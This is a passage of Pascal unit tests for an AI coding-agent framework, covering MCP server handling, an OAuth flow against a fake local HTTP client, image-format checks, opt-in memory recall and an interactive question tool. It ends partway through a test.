{ ── W2-T4：安装桥命中 / 拒绝取消 / 无 provider 保持 ─────────────────────── }
procedure TestMcpBridgeInstallHit;
var
  R: TMcpElicitResult;
begin
  McpUninstallQuestionBridge;
  ClearQuestionProvider;
  SetQuestionProvider(@W2BridgeAccept);
  McpInstallQuestionBridge;
  try
    R := McpElicit('srv1', 'tok123', 'approve?');
    CheckFalse(R.Cancelled, 'installed bridge accept not cancelled');
    CheckEqual('tok123', R.Value, 'bridge value echoes key');
  finally
    McpUninstallQuestionBridge;
    ClearQuestionProvider;
  end;
end;

procedure TestMcpBridgeRefuseCancelled;
var
  R: TMcpElicitResult;
begin
  McpUninstallQuestionBridge;
  ClearQuestionProvider;
  SetQuestionProvider(@W2BridgeRefuse);
  McpInstallQuestionBridge;
  try
    R := McpElicit('srv1', 'tok123', 'approve?');
    CheckTrue(R.Cancelled, 'refuse cancels');
    CheckEqual('', R.Value, 'refuse empty value');
  finally
    McpUninstallQuestionBridge;
    ClearQuestionProvider;
  end;
end;

procedure TestMcpBridgeInstalledNoProviderHolds;
var
  R: TMcpElicitResult;
begin
  McpUninstallQuestionBridge;
  ClearQuestionProvider;
  McpInstallQuestionBridge;
  try
    R := McpElicit('srv1', 'tok123', 'approve?');
    CheckTrue(R.Cancelled, 'installed bridge without provider cancels');
    CheckEqual('', R.Value, 'no-provider empty value');
  finally
    McpUninstallQuestionBridge;
    ClearQuestionProvider;
  end;
end;

{ ── W2-T6：关闭→failed + ToolListChanged 广播 ───────────────────────────── }
procedure TestMcpCloseBroadcasts;
var
  D: TMcpServerDef;
  H: THookRegistry;
  S: code888.tools.mcp.store.TMcpStore;
begin
  McpClear;
  W2HookHits := 0;
  H := THookRegistry.Create;
  try
    H.RegisterObserveHook(htWorkspaceEvent, @W2HookCount, '', 'w2-test');
    D.Name := 'closeme';
    D.Command := 'mcp-closeme';
    D.Url := '';
    D.State := mssAlive;
    CheckTrue(McpRegisterServer(D), 'server in');
    CheckTrue(McpMarkServer('closeme', mssAlive), 'alive');
    S := code888.tools.mcp.store.GetMcpStore;
    CheckTrue(McpCloseAndBroadcast(S, H, 'closeme'), 'close broadcasts');
    CheckTrue(McpServerState('closeme') = mssDead, 'close maps to failed');
    CheckEqual(1, W2HookHits, 'one ToolListChanged fire');
    CheckFalse(McpCloseAndBroadcast(S, H, 'ghost'), 'unknown close false');
    CheckEqual(1, W2HookHits, 'no fire for unknown');
    CheckFalse(McpCloseAndBroadcast(nil, H, 'closeme'), 'nil store false');
  finally
    H.Free;
    McpClear;
  end;
end;

{ ── W2-T7：命名 Raw/Display + 准入四错 ──────────────────────────────────── }
procedure TestMcpShapeRawDisplayCheck;
var
  E: TMcpAdmissionError;
begin
  CheckTrue(McpCheckName('srv', 'tool', E), 'clean admitted');
  CheckTrue(E = maeOk, 'clean maeOk');
  CheckFalse(McpCheckName('', 'tool', E), 'empty refused');
  CheckTrue(E = maeEmpty, 'empty maeEmpty');
  CheckFalse(McpCheckName('a__b', 'tool', E), 'dunder refused');
  CheckTrue(E = maeHasDoubleUnderscore, 'dunder error kind');
  CheckFalse(McpCheckName('9bad', 'tool', E), 'bad start refused');
  CheckTrue(E = maeBadCharset, 'start error kind');
  CheckFalse(McpCheckName('has space', 'tool', E), 'charset refused');
  CheckTrue(E = maeBadCharset, 'charset error kind');
  CheckFalse(McpCheckName('s123456789012345678901234567890123456789012345678901234567890123456789', 'tool', E), 'name cap refused');
  CheckTrue(E = maeTooLong, 'cap error kind');
  CheckEqual('s__t', McpRawToolName('s', 't'), 'raw strict name');
  CheckEqual('', McpRawToolName('a__b', 't'), 'raw dunder empty');
  CheckEqual('s__t', McpDisplayToolName('s', 't'), 'display clean');
  CheckEqual('a_b__c_d', McpDisplayToolName('a b', 'c!d'), 'display bleached');
end;

{ ── W2-T7：stash/forget + disabled 文件往返 + 0600 ──────────────────────── }
procedure TestMcpShapeStashForgetDisabledFile;
var
  D: TMcpServerDef;
  Tmp, P: string;
  Tools: TStringArray;
begin
  McpClear;
  Tmp := MakeTmpDir;
  try
    SetLength(Tools, 2);
    Tools[0] := 's1__a';
    Tools[1] := 's1__b';
    CheckTrue(McpStashTools(Tools), 'stash in');
    CheckEqual(2, Length(McpListStash), 'stash kept');
    McpClearStash;
    CheckEqual(0, Length(McpListStash), 'stash cleared');
    D.Name := 'fg1';
    D.Command := 'mcp-fg1';
    D.Url := '';
    D.State := mssAlive;
    CheckTrue(McpRegisterServer(D), 'server in');
    CheckTrue(McpForgetServer('fg1'), 'forget ok');
    CheckTrue(McpServerState('fg1') = mssUnknown, 'forgotten unknown');
    CheckFalse(McpForgetServer('fg1'), 'double forget false');
    D.Name := 'dp1';
    D.Command := 'mcp-dp1';
    CheckTrue(McpRegisterServer(D), 'disabled server in');
    CheckTrue(McpDisableTool('dp1', 'call'), 'disabled');
    CheckTrue(McpSaveDisabled(Tmp), 'saved');
    P := PathJoin2(Tmp, 'mcp-disabled.json');
    CheckTrue(Exists(P), 'disabled file exists');
    CheckTrue(Stat(P).Permission = TFilePermission($180), 'disabled file 0600');
    CheckTrue(McpEnableTool('dp1', 'call'), 'enabled');
    CheckTrue(McpLoadDisabled(Tmp), 'loaded');
    CheckTrue(McpIsDisabled('dp1', 'call'), 'disabled restored');
  finally
    CleanupTmpDir(Tmp);
    McpClear;
  end;
end;

{ ── W2-T3：lane 声明跳过 disabled（SetToolLane 未知名 False 作红绿判据） ── }
procedure TestMcpAssemblyLaneSkipsDisabled;
var
  Reg: TToolRegistry;
  D: TMcpServerDef;
begin
  McpClear;
  try
    D.Name := 'lanedis';
    D.Command := 'mcp-lanedis';
    D.Url := '';
    D.State := mssAlive;
    CheckTrue(McpRegisterServer(D), 'server in');
    CheckTrue(McpDisableTool('lanedis', 'call'), 'disabled');
    Reg := CreateToolRegistry;
    try
      CheckTrue(RegisterMcpToolsTo(Reg, nil), 'assembled');
      CheckTrue(DeclareMcpLanes(Reg), 'lanes ok despite disabled skip');
    finally
      FreeToolRegistry(Reg);
    end;
  finally
    McpClear;
  end;
end;

{ ── W2-T5：OAuth 传输桥 fake HTTP 全程 ──────────────────────────────────── }
procedure TestMcpOAuthTransportFake;
var
  S: code888.tools.mcp.store.TMcpStore;
  D: TMcpServerDef;
  Tmp, P, SContent: string;
  Url, State, Verifier, Err: string;
  Fake: IHttpClient;
begin
  McpClear;
  Tmp := MakeTmpDir;
  try
    D.Name := 'oauthw2';
    D.Command := 'mcp-oauthw2';
    D.Url := '';
    D.State := mssAlive;
    CheckTrue(McpRegisterServer(D), 'server in');
    S := code888.tools.mcp.store.GetMcpStore;
    CheckTrue(code888.tools.mcp.oauth.McpOAuthAuthorizeUrl(S, 'oauthw2',
      'client1', 'http://127.0.0.1:9/cb', 'scope1', 'http://127.0.0.1:9/auth',
      'http://127.0.0.1:9/token', 1700000000, Url, State, Verifier, Err),
      'authorize ok');
    CheckTrue(Pos('response_type=code', Url) > 0, 'url carries code flow');
    CheckTrue(Pos('code_challenge_method=S256', Url) > 0, 'url carries S256');
    CheckTrue((State <> '') and (Verifier <> ''), 'state plus verifier issued');
    CheckFalse(code888.tools.mcp.oauth.McpOAuthAuthorizeUrl(S, 'oauthw2',
      'client1', '', 'scope1', 'http://127.0.0.1:9/auth',
      'http://127.0.0.1:9/token', 1700000000, Url, State, Verifier, Err),
      'headless authorize refused');
    CheckTrue(Err = code888.tools.mcp.oauth.kMcpOAuthNeedsLogin, 'headless gate');
    Fake := TW2FakeHttp.Create('{"access_token":"sekret"}', 200);
    CheckTrue(code888.tools.mcp.oauth.McpOAuthExchangeCode(S, 'oauthw2',
      'code1', 'verifier1', 'http://127.0.0.1:9/cb', 'client1',
      'http://127.0.0.1:9/auth', 'http://127.0.0.1:9/token', Tmp, Fake, Err),
      'exchange ok');
    CheckTrue(McpOAuthState('oauthw2') = mosReady, 'ready after grant');
    P := PathJoin2(Tmp, 'mcp-auth.json');
    CheckTrue(Exists(P), 'auth file exists');
    CheckTrue(Stat(P).Permission = TFilePermission($180), 'auth file 0600');
    CheckTrue(TryReadFileText(P, SContent), 'auth file readable');
    CheckTrue(Pos('"server":"oauthw2"', SContent) > 0, 'auth binds server');
    CheckTrue(Pos('"access_token":"sekret"', SContent) > 0, 'auth binds access token');
    CheckTrue(Pos('"token_url":"http://127.0.0.1:9/token"', SContent) > 0, 'auth binds token url');
    CheckFalse(McpOAuthNeedsLogin('oauthw2'), 'no login when ready');
    CheckTrue(McpOAuthReset('oauthw2'), 'reset ok');
    CheckTrue(McpOAuthNeedsLogin('oauthw2'), 'login needed when idle');
    CheckTrue(McpOAuthBegin('oauthw2'), 're-begin ok');
    Fake := TW2FakeHttp.Create('{"error":"denied"}', 200);
    CheckFalse(code888.tools.mcp.oauth.McpOAuthExchangeCode(S, 'oauthw2',
      'code2', 'verifier2', 'http://127.0.0.1:9/cb', 'client1',
      'http://127.0.0.1:9/auth', 'http://127.0.0.1:9/token', Tmp, Fake, Err),
      'denied exchange false');
    CheckTrue(McpOAuthState('oauthw2') = mosFailed, 'failed after deny');
    Fake := TW2FakeHttp.Create('{"access_token":"sekret2","refresh_token":"refresh2"}', 200);
    CheckTrue(code888.tools.mcp.oauth.McpOAuthRefreshToken(S, 'oauthw2',
      'client1', 'http://127.0.0.1:9/auth', 'http://127.0.0.1:9/token',
      'refresh1', Tmp, Fake, Err), 'refresh ok');
    P := PathJoin2(Tmp, 'mcp-auth.json');
    CheckTrue(TryReadFileText(P, SContent), 'refresh file readable');
    CheckTrue(Pos('"access_token":"sekret2"', SContent) > 0, 'refresh binds new access token');
    CheckTrue(Pos('"refresh_token":"refresh2"', SContent) > 0, 'refresh binds new refresh token');
    CheckTrue(code888.tools.mcp.oauth.McpOAuthEvict(S, 'oauthw2'), 'evict ok');
    CheckTrue(McpOAuthState('oauthw2') = mosIdle, 'idle after evict');
    CheckFalse(code888.tools.mcp.oauth.McpOAuthExchangeCode(S, 'oauthw2',
      'code3', 'verifier3', 'http://127.0.0.1:9/cb', 'client1',
      'http://127.0.0.1:9/auth', 'http://127.0.0.1:9/token', Tmp, nil, Err),
      'nil client refused');
  finally
    CleanupTmpDir(Tmp);
    McpClear;
  end;
end;

procedure TestMcpOAuthRefreshDeniedHoldsReady;
var
  S: code888.tools.mcp.store.TMcpStore;
  D: TMcpServerDef;
  Tmp, Url, State, Verifier, Err: string;
  Fake: IHttpClient;
begin
  McpClear;
  Tmp := MakeTmpDir;
  try
    D.Name := 'oauthrf';
    D.Command := 'mcp-oauthrf';
    D.Url := '';
    D.State := mssAlive;
    CheckTrue(McpRegisterServer(D), 'server in');
    S := code888.tools.mcp.store.GetMcpStore;
    CheckTrue(code888.tools.mcp.oauth.McpOAuthAuthorizeUrl(S, 'oauthrf',
      'client1', 'http://127.0.0.1:9/cb', 'scope1', 'http://127.0.0.1:9/auth',
      'http://127.0.0.1:9/token', 1700000000, Url, State, Verifier, Err),
      'authorize ok');
    Fake := TW2FakeHttp.Create('{"access_token":"sekret"}', 200);
    CheckTrue(code888.tools.mcp.oauth.McpOAuthExchangeCode(S, 'oauthrf',
      'code1', 'verifier1', 'http://127.0.0.1:9/cb', 'client1',
      'http://127.0.0.1:9/auth', 'http://127.0.0.1:9/token', Tmp, Fake, Err),
      'exchange ok');
    CheckTrue(McpOAuthState('oauthrf') = mosReady, 'ready after grant');
    Fake := TW2FakeHttp.Create('{"error":"denied"}', 200);
    CheckFalse(code888.tools.mcp.oauth.McpOAuthRefreshToken(S, 'oauthrf',
      'client1', 'http://127.0.0.1:9/auth', 'http://127.0.0.1:9/token',
      'refresh1', Tmp, Fake, Err), 'denied refresh false');
    CheckTrue(Pos('refresh denied', Err) > 0, 'refresh deny reason named');
    CheckTrue(McpOAuthState('oauthrf') = mosReady, 'ready holds after deny');
  finally
    CleanupTmpDir(Tmp);
    McpClear;
  end;
end;

procedure TestMcpOAuthPersistFailureFailsClosed;
var
  S: code888.tools.mcp.store.TMcpStore;
  D: TMcpServerDef;
  Tmp, Url, State, Verifier, Err: string;
  Fake: IHttpClient;
begin
  McpClear;
  Tmp := MakeTmpDir;
  try
    D.Name := 'oauthpf';
    D.Command := 'mcp-oauthpf';
    D.Url := '';
    D.State := mssAlive;
    CheckTrue(McpRegisterServer(D), 'server in');
    S := code888.tools.mcp.store.GetMcpStore;
    CheckTrue(code888.tools.mcp.oauth.McpOAuthAuthorizeUrl(S, 'oauthpf',
      'client1', 'http://127.0.0.1:9/cb', 'scope1', 'http://127.0.0.1:9/auth',
      'http://127.0.0.1:9/token', 1700000000, Url, State, Verifier, Err),
      'authorize ok');
    Fake := TW2FakeHttp.Create('{"access_token":"sekret"}', 200);
    CheckFalse(code888.tools.mcp.oauth.McpOAuthExchangeCode(S, 'oauthpf',
      'code1', 'verifier1', 'http://127.0.0.1:9/cb', 'client1',
      'http://127.0.0.1:9/auth', 'http://127.0.0.1:9/token',
      PathJoin2(Tmp, 'no-such-dir'), Fake, Err), 'unpersisted grant refused');
    CheckTrue(Pos('persist failed', Err) > 0, 'persist reason named');
    CheckTrue(McpOAuthState('oauthpf') = mosIdle, 'idle after persist fail');
  finally
    CleanupTmpDir(Tmp);
    McpClear;
  end;
end;

procedure TestRegistryMeta;
var
  T: string;
  V: string;
  P: Boolean;
  Reg: TToolRegistry;
  Spec: TToolSpec;
begin
  Reg := CreateToolRegistry;
  try
    CheckFalse(Reg.GetMeta('nope', T, V, P), 'unknown false');
    CheckEqual('', T, 'unknown taxonomy empty');
    CheckFalse(Reg.SetMeta('nope', 'fs', '1.0', True), 'set unknown false');
    CheckTrue(Reg.RegisterCap('m', 'd', TOwnedJson('{}'), pcRead, seNone,
      @K61StubInvoke, DefaultToolCapabilities), 'registered');
    CheckTrue(Reg.GetMeta('m', T, V, P), 'registered readable');
    CheckEqual('', T, 'taxonomy defaults empty');
    CheckEqual('', V, 'version defaults empty');
    CheckFalse(P, 'persisted defaults false');
    CheckTrue(Reg.SetMeta('m', 'search', '2.0', True), 'meta set');
    CheckTrue(Reg.GetMeta('m', T, V, P), 'meta read');
    CheckEqual('search', T, 'taxonomy kept');
    CheckEqual('2.0', V, 'version kept');
    CheckTrue(P, 'persisted kept');
    CheckTrue(Reg.FindSpec('m', Spec), 'existing signature intact');
    CheckEqual('m', Spec.Name, 'spec name intact');
  finally
    FreeToolRegistry(Reg);
  end;
end;

{ ── K6.9：多媒体生成网关 ───────────────────────────────────────────── }

function K69Run(const AJson: string; out AText: string; out AOk: Boolean): Boolean;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Res: TToolResult;
begin
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  TryJsonParse(AJson, Doc);
  CheckTrue(Assigned(Doc), 'media input parses');
  Result := ToolImageGenerate(Ctx, Doc.Root, Res);
  AOk := Res.Ok;
  AText := string(Res.Error) + string(Res.Text);
end;

procedure TestMediaSchema;
var
  Text: string;
  Ok: Boolean;
begin
  CheckFalse(K69Run('{"size":"1024x1024"}', Text, Ok), 'prompt required');
  CheckTrue(Pos('prompt', Text) > 0, 'prompt named');
  CheckFalse(K69Run('{"prompt":"a cat","size":"9x9"}', Text, Ok), 'size enum');
  CheckTrue(Pos('size', Text) > 0, 'size named');
  CheckFalse(K69Run('{"prompt":"a cat","count":9}', Text, Ok), 'count cap');
  CheckTrue(Pos('count', Text) > 0, 'count named');
  CheckFalse(K69Run('{"prompt":"a cat","kind":"voice"}', Text, Ok),
    'voice refused');
  CheckTrue(Pos('successor', Text) > 0, 'voice successor named');
end;

procedure TestMediaFailClosed;
var
  Text: string;
  Ok: Boolean;
begin
  CheckFalse(K69Run('{"prompt":"a cat on a mat"}', Text, Ok),
    'unconfigured fail-closed');
  CheckTrue(Pos('not configured', Text) > 0, 'named refusal');
  CheckTrue(Pos('1024x1024', Text) > 0, 'validated size echoed');
  CheckFalse(Ok, 'result not ok');
end;

procedure TestMediaRegistered;
var
  Spec: TToolSpec;
begin
  CheckTrue(RegisterPhase3Tools, 'register phase 3');
  CheckTrue(FindToolSpec(TOOL_IMAGE_GENERATE, Spec), 'gateway registered');
  CheckEqual(Ord(pcNet), Ord(Spec.Class_), 'pcNet verdict');
  CheckTrue(Assigned(FindTool(TOOL_IMAGE_GENERATE)), 'invoke bound');
  ClearTools;
end;

{ ── K13：校验链五级门（最小 PNG fixture逐级断言；截断/BMP/GIF 经头探语义） ─ }
function K13PngFixture(AWidth, AHeight: Integer): TBytes;
var
  CrcTab: array[0..255] of LongWord;
  C: LongWord;
  Body, Ihdr, Empty: TBytes;

  procedure PutU32(var B: TBytes; V: LongWord);
  begin
    SetLength(B, Length(B) + 4);
    B[High(B) - 3] := Byte(V shr 24);
    B[High(B) - 2] := Byte(V shr 16);
    B[High(B) - 1] := Byte(V shr 8);
    B[High(B)] := Byte(V);
  end;

  function CrcOf(const B: TBytes): LongWord;
  var
    K: Integer;
  begin
    Result := $FFFFFFFF;
    for K := 0 to High(B) do
      Result := CrcTab[(Result xor B[K]) and $FF] xor (Result shr 8);
    Result := Result xor $FFFFFFFF;
  end;

  procedure AddChunk(const ATag: string; const AData: TBytes);
  var
    L, M: Integer;
  begin
    L := Length(Result);
    SetLength(Result, L + 12 + Length(AData));
    Result[L] := Byte(Length(AData) shr 24);
    Result[L + 1] := Byte(Length(AData) shr 16);
    Result[L + 2] := Byte(Length(AData) shr 8);
    Result[L + 3] := Byte(Length(AData));
    for M := 1 to 4 do
      Result[L + 3 + M] := Byte(ATag[M]);
    for M := 0 to High(AData) do
      Result[L + 8 + M] := AData[M];
    C := CrcOf(Copy(Result, L + 4, 4 + Length(AData)));
    Result[L + 8 + Length(AData)] := Byte(C shr 24);
    Result[L + 9 + Length(AData)] := Byte(C shr 16);
    Result[L + 10 + Length(AData)] := Byte(C shr 8);
    Result[L + 11 + Length(AData)] := Byte(C);
  end;

var
  CI, CJ: Integer;
begin
  for CI := 0 to 255 do
  begin
    C := CI;
    for CJ := 0 to 7 do
      if (C and 1) = 1 then
        C := $EDB88320 xor (C shr 1)
      else
        C := C shr 1;
    CrcTab[CI] := C;
  end;
  SetLength(Result, 8);
  Result[0] := 137; Result[1] := 80; Result[2] := 78; Result[3] := 71;
  Result[4] := 13; Result[5] := 10; Result[6] := 26; Result[7] := 10;
  SetLength(Ihdr, 13);
  Ihdr[0] := Byte(AWidth shr 24); Ihdr[1] := Byte(AWidth shr 16);
  Ihdr[2] := Byte(AWidth shr 8); Ihdr[3] := Byte(AWidth);
  Ihdr[4] := Byte(AHeight shr 24); Ihdr[5] := Byte(AHeight shr 16);
  Ihdr[6] := Byte(AHeight shr 8); Ihdr[7] := Byte(AHeight);
  Ihdr[8] := 8; Ihdr[9] := 2; Ihdr[10] := 0; Ihdr[11] := 0; Ihdr[12] := 0;
  AddChunk('IHDR', Ihdr);
  { IDAT 空载荷经 zlib 空块（0x78 0x01 0x01 0x00 0x00 0xFF 0xFF 0x00 0x00 0x00 0x01)；
    头探只读 IHDR，IDAT 内容不影响门测 }
  SetLength(Body, 11);
  Body[0] := $78; Body[1] := $01; Body[2] := $01; Body[3] := $00; Body[4] := $00;
  Body[5] := $FF; Body[6] := $FF; Body[7] := $00; Body[8] := $00;
  Body[9] := $00; Body[10] := $01;
  AddChunk('IDAT', Body);
  SetLength(Empty, 0);
  AddChunk('IEND', Empty);
end;

procedure TestMediaInspectGates;
var
  V: TImageInspectVerdict;
  D: string;
  Png, Trunc, Gif: TBytes;
  I: Integer;
  GS: string;
begin
  Png := K13PngFixture(4, 4);
  CheckTrue(ImageInspectBytes(Png, V, D), 'png passes');
  CheckTrue(V = iivOk, 'verdict ok');
  CheckEqual('png', D, 'detail names format');
  SetLength(Trunc, 0);
  CheckFalse(ImageInspectBytes(Trunc, V, D), 'empty refused');
  CheckTrue(V = iivSniffFail, 'empty sniff fail');
  CheckFalse(ImageInspectBytes(Copy(Png, 0, 10), V, D), 'truncated header refused');
  CheckTrue(V = iivTruncated, 'truncated verdict');
  GS := 'GIF89a' + #1#0#1#0#128#0#0;
  SetLength(Gif, Length(GS));
  for I := 1 to Length(GS) do
    Gif[I - 1] := Byte(GS[I]);
  CheckTrue(ImageInspectBytes(Gif, V, D),
    'minimal gif header probes');
  CheckTrue(V = iivOk, 'gif verdict ok');
  CheckFalse(ImageInspectBytes(Copy(Gif, 0, 4), V, D),
    'gif prefix alone refused');
end;

procedure TestMemoryDefaultOff;
var
  Store: TMemChunkArray;
  Hits: TMemChunkArray;
  D: TMemDecision;
begin
  Store := nil;
  MemSetEnabled(False);
  CheckFalse(MemEnabled, 'default off');
  CheckFalse(MemRemember(Store, 'hello'), 'remember noop when off');
  CheckEqual(0, Length(Store), 'nothing stored');
  CheckEqual(0, Length(MemSearch(Store, 'hello', 10)), 'search empty');
  Hits := nil;
  D := MemCarryover(Store, 'hello', 10);
  CheckEqual(0, Length(D.ChunkIds), 'no decision ids');
  CheckEqual('', D.Text, 'no carryover text');
end;

procedure TestMemoryChunk;
var
  P: TStringArray;
  Long: string;
  I: Integer;
begin
  P := MemChunkText('');
  CheckEqual(0, Length(P), 'empty nil');
  P := MemChunkText('one para');
  CheckEqual(1, Length(P), 'single chunk');
  CheckEqual('one para', P[0], 'chunk text');
  P := MemChunkText('first' + #10#10 + 'second');
  CheckEqual(2, Length(P), 'blank line splits');
  Long := '';
  for I := 1 to 1200 do
    Long := Long + 'x';
  P := MemChunkText(Long);
  CheckEqual(3, Length(P), 'long splits by cap');
  CheckEqual(500, Length(P[0]), 'cap length');
end;

procedure TestMemoryRecallLoop;
var
  Store: TMemChunkArray;
  Hits: TMemChunkArray;
  D: TMemDecision;
begin
  Store := nil;
  MemSetEnabled(True);
  try
    CheckTrue(MemRemember(Store, 'deploy uses blue-green strategy'), 'remember');
    CheckTrue(MemRemember(Store, 'unrelated lunch menu'), 'remember two');
    CheckEqual(2, Length(Store), 'two chunks');
    CheckTrue(Store[0].Id <> Store[1].Id, 'stable distinct ids');
    Hits := MemSearch(Store, 'BLUE-green', 10);
    CheckEqual(1, Length(Hits), 'case-insensitive recall');
    CheckEqual(Store[0].Id, Hits[0].Id, 'right chunk');
    Hits := MemSearch(Store, 'no-such-thing', 10);
    CheckEqual(0, Length(Hits), 'miss empty');
    D := MemCarryover(Store, 'deploy', 10);
    CheckEqual(1, Length(D.ChunkIds), 'one decision id');
    CheckEqual(Store[0].Id, D.ChunkIds[0], 'decision carries id');
    CheckTrue(Pos('recall:deploy', D.Reason) > 0, 'reason explains');
    CheckTrue(Pos('blue-green', D.Text) > 0, 'carryover carries text');
  finally
    MemSetEnabled(False);
  end;
end;

procedure TestMemoryPersistVersioned;
var
  Store, Back: TMemChunkArray;
  Base: string;
begin
  Store := nil;
  Base := MakeTmpDir + '/mem';
  MemSetEnabled(True);
  try
    CheckTrue(MemRemember(Store, 'persist me'), 'remember');
    CheckTrue(MemSave(Base, Store), 'save versioned');
    CheckTrue(MemLoad(Base, Back), 'load versioned');
    CheckEqual(1, Length(Back), 'one chunk back');
    CheckEqual(Store[0].Id, Back[0].Id, 'id stable');
    CheckEqual('persist me', Back[0].Text, 'text stable');
    CheckFalse(MemSave('', Store), 'empty base refused');
    CheckTrue(MemLoad('/nonexistent-k62-zz', Back), 'missing file first-run');
    CheckEqual(0, Length(Back), 'first-run empty store');
    WriteFileText(PathJoin(PathJoin(Base, 'v1'), 'chunks.json'), 'garbage{{{');
    CheckFalse(MemLoad(Base, Back), 'corrupt file false');
  finally
    MemSetEnabled(False);
    CleanupTmpDir(Base);
  end;
end;

procedure TestMemoryDecisionOnTrack;
var
  Store: TMemChunkArray;
  D: TMemDecision;
  Ev: TEvent;
  Sess: TSession;
  Got: TEvent;
begin
  Store := nil;
  MemSetEnabled(True);
  try
    CheckTrue(MemRemember(Store, 'track this decision'), 'remember');
    D := MemCarryover(Store, 'track', 10);
    CheckTrue(Length(D.ChunkIds) = 1, 'decision made');
    Ev := MemDecisionEvent('ev-1', '2026-09-23T00:00:00Z', D);
    CheckEqual(EK_MEMORY_RECALLED, Ev.Kind, 'decision kind');
    CheckTrue(IsStableEventKind(Ev.Kind), 'kind is stable per protocol');
    Sess := TSession.Create('sess-k62');
    try
      Sess.AppendEvent(Ev);
      CheckEqual(1, Sess.EventCount, 'one event on track');
      Got := Sess.GetEvent(0);
      CheckEqual(EK_MEMORY_RECALLED, Got.Kind, 'track carries decision');
      CheckTrue(Pos('mem-', string(Got.Payload)) > 0, 'payload carries ids');
    finally
      Sess.Free;
    end;
  finally
    MemSetEnabled(False);
  end;
end;

{ ── Wave 1 刀 3：反问工具 ─────────────────────────────────────────────── }

function StubAnswerSingle(const Questions: TQuestionArray): TQuestionAnswerArray;
begin
  SetLength(Result, 1);
  SetLength(Result[0], 1);
  Result[0][0] := 'beta';
end;

function StubAnswerMulti(const Questions: TQuestionArray): TQuestionAnswerArray;
begin
  SetLength(Result, Length(Questions));
  SetLength(Result[0], 2);
  Result[0][0] := 'a';
  Result[0][1] := 'c';
  if Length(Questions) > 1 then
  begin
    SetLength(Result[1], 1);
    Result[1][0] := 'y';
  end;
end;

function StubAnswerBogus(const Questions: TQuestionArray): TQuestionAnswerArray;
begin
  SetLength(Result, 1);
  SetLength(Result[0], 1);
  Result[0][0] := 'not-an-option';
end;

function StubAnswerTwo(const Questions: TQuestionArray): TQuestionAnswerArray;
begin
  SetLength(Result, 1);
  SetLength(Result[0], 2);
  Result[0][0] := 'a';
  Result[0][1] := 'b';
end;

function RunQuestion(const AJson: string; out AText: string;
  out AOk: Boolean): Boolean;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Res: TToolResult;
begin
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  TryJsonParse(AJson, Doc);
  CheckTrue(Assigned(Doc), 'question input parses');
  Result := ToolQuestion(Ctx, Doc.Root, Res);
  AOk := Res.Ok;
  if Res.Ok then
    AText := Res.Text
  else
    AText := Res.Error;
end;

procedure TestQuestionSingle;
var
  Text: string;
  Ok: Boolean;
begin
  SetQuestionProvider(@StubAnswerSingle);
  try
    CheckTrue(RunQuestion('{"questions":[{"header":"pick","question":"which?","options":["alpha","beta"]}]}',
      Text, Ok), 'runs');
    CheckTrue(Ok, 'ok');
    CheckTrue(Pos('"header":"pick"', Text) > 0, 'header echoed');
    CheckTrue(Pos('"selected":["beta"]', Text) > 0, 'selection echoed');
  finally
    ClearQuestionProvider;
  end;
end;

procedure TestQuestionMulti;
var
  Text: string;
  Ok: Boolean;
begin
  SetQuestionProvider(@StubAnswerMulti);
  try
    CheckTrue(RunQuestion('{"questions":[{"question":"letters?","multi_select":true,"options":["a","b","c"]}]}',
      Text, Ok), 'runs');
    CheckTrue(Ok, 'ok');
    CheckTrue(Pos('"selected":["a","c"]', Text) > 0, 'multi echoed');
  finally
    ClearQuestionProvider;
  end;
end;

procedure TestQuestionHeadless;
var
  Text: string;
  Ok: Boolean;
  Ran: Boolean;
begin
  ClearQuestionProvider;
  Ran := RunQuestion('{"questions":[{"header":"h","question":"q?","options":["x"]}]}',
    Text, Ok);
  CheckFalse(Ran, 'headless does not run');
  CheckFalse(Ok, 'headless not ok');
  CheckTrue(Pos('interactive', Text) > 0, 'mentions channel');
  CheckTrue(Pos('q?', Text) > 0, 'question recorded');
end;

procedure TestQuestionBadLabel;
var
  Text: string;
  Ok: Boolean;
  Ran: Boolean;
begin
  SetQuestionProvider(@StubAnswerBogus);
  try
    Ran := RunQuestion('{"questions":[{"question":"q?","options":["a"]}]}',
      Text, Ok);
    CheckFalse(Ran, 'bogus label fails');
    CheckFalse(Ok, 'not ok');
  finally
    ClearQuestionProvider;
  end;
end;

procedure TestQuestionEmpty;
var
  Text: string;
  Ok: Boolean;
  Ran: Boolean;
begin
  SetQuestionProvider(@StubAnswerSingle);
  try
    Ran := RunQuestion('{"questions":[]}', Text, Ok);
    CheckFalse(Ran, 'empty questions fail');
    CheckFalse(Ok, 'not ok');
  finally
    ClearQuestionProvider;
  end;
end;

procedure TestQuestionNoOptions;
var
  Text: string;
  Ok: Boolean;
  Ran: Boolean;
begin
  SetQuestionProvider(@StubAnswerSingle);
  try
    Ran := RunQuestion('{"questions":[{"question":"q?","options":[]}]}',
      Text, Ok);
    CheckFalse(Ran, 'optionless fails');
    CheckFalse(Ok, 'not ok');
  finally
    ClearQuestionProvider;
  end;
end;

procedure TestQuestionCaps;
var
  Text: string;
  Ok: Boolean;
  Ran: Boolean;
  I: Integer;
  Big: string;
begin
  SetQuestionProvider(@StubAnswerSingle);
  try
    Big := '{"questions":[';
    for I := 1 to 9 do
    begin
      if I > 1 then
        Big := Big + ',';
      Big := Big + '{"question":"q' + IntToStr(I) + '","options":["a"]}';
    end;
    Big := Big + ']}';
    Ran := RunQuestion(Big, Text, Ok);
    CheckFalse(Ran, 'nine questions capped');
    CheckFalse(Ok, 'not ok');
    CheckTrue(Pos('too many questions', Text) > 0, 'cap reason');
  finally
    ClearQuestionProvider;
  end;
end;

{ P2-119：残余双腿单源直测（QuestionTooManyText /
  QuestionAnswerCountText，题数帽一腿 + 答数对齐一腿双腿生产同调：
  纯函数同参确定 + 字面全串双钉住 + 真路题数帽腿等值；
  改词即两处生产 + 本腿同红） }
procedure TestQuestionResidualSingleSource;
var
  Text: string;
  Ok: Boolean;
  Ran: Boolean;
  I: Integer;
  Big: string;
  Doc: IJsonDocument;
  Qs: TQuestionArray;
  Err: string;
begin
  CheckEqual(QuestionTooManyText(8),
    QuestionTooManyText(8),
    'question too-many wrapper deterministic');
  CheckEqual('too many questions (max 8)',
    QuestionTooManyText(8), 'too-many leg pinned');
  CheckEqual('answer count must match question count',
    QuestionAnswerCountText, 'answer-count leg pinned');
  SetQuestionProvider(@StubAnswerSingle);
  try
    Big := '{"questions":[';
